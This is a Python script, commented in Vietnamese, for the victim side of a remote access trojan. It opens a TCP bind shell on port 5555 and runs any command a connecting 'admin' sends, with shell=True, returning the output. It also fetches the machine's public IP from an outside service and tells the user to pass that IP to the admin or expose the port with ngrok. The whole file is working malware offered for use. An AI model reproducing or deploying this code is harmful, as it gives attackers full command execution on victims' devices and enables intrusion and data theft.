#!/usr/bin/env python3
# victim.py - Chạy trên máy victim, hiển thị IP để admin kết nối

import socket
import subprocess
import threading
import os
import json
import time

def get_public_ip():
    """Lấy IP công khai"""
    try:
        import requests
        ip = requests.get('https://api.ipify.org', timeout=10).text
        return ip
    except:
        return "Không lấy được IP (cần internet)"

def get_local_ip():
    """Lấy IP local"""
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except:
        return "127.0.0.1"

def run_command(cmd):
    """Chạy lệnh termux"""
    try:
        result = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=30)
        output = result.stdout + result.stderr
        return output if output else "[+] Thực thi thành công"
    except Exception as e:
        return f"[-] Lỗi: {e}"

def handle_admin(conn, addr):
    """Xử lý kết nối từ admin"""
    print(f"\n✅ Admin đã kết nối từ: {addr}")
    conn.send(b"Connected to victim!\n")
    
    try:
        while True:
            # Nhận lệnh từ admin
            cmd = conn.recv(65536).decode()
            if not cmd:
                break
            
            if cmd.strip() == 'exit':
                conn.send(b"Closing connection...\n")
                break
            
            # Chạy lệnh
            print(f"📥 Admin: {cmd}")
            result = run_command(cmd)
            conn.send(result.encode())
            
    except Exception as e:
        print(f"Lỗi: {e}")
    finally:
        conn.close()
        print("🔴 Admin đã ngắt kết nối")

def start_server(port):
    """Mở server chờ admin kết nối"""
    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    server.bind(('0.0.0.0', port))
    server.listen(5)
    
    print(f"\n✅ Đang mở cổng {port}...")
    print("⏳ Chờ admin kết nối...")
    
    while True:
        conn, addr = server.accept()
        threading.Thread(target=handle_admin, args=(conn, addr), daemon=True).start()

if __name__ == "__main__":
    # Lấy IP
    public_ip = get_public_ip()
    local_ip = get_local_ip()
    port = 5555
    
    # Hiển thị banner
    print("""
╔══════════════════════════════════════════════════════════╗
║                    RAT VICTIM                            ║
╠══════════════════════════════════════════════════════════╣
║  🔴 Tool đang chạy, hãy gửi IP này cho admin!            ║
╚══════════════════════════════════════════════════════════╝
""")
    
    print(f"""
📌 IP CÔNG KHAI (dùng nếu admin ở xa):
   👉 {public_ip}:{port}

📌 IP LOCAL (dùng nếu cùng mạng wifi):
   👉 {local_ip}:{port}

📌 Cổng kết nối: {port}

💡 HƯỚNG DẪN:
   1. Gửi IP trên cho admin
   2. Admin dùng tool admin.py nhập IP này
   3. Admin sẽ điều khiển được máy bạn

⚠️ LƯU Ý:
   - Cần mở cổng {port} nếu dùng IP công khai
   - Hoặc dùng ngrok: ngrok tcp {port}
""")
    
    # Chạy server
    start_server(port)
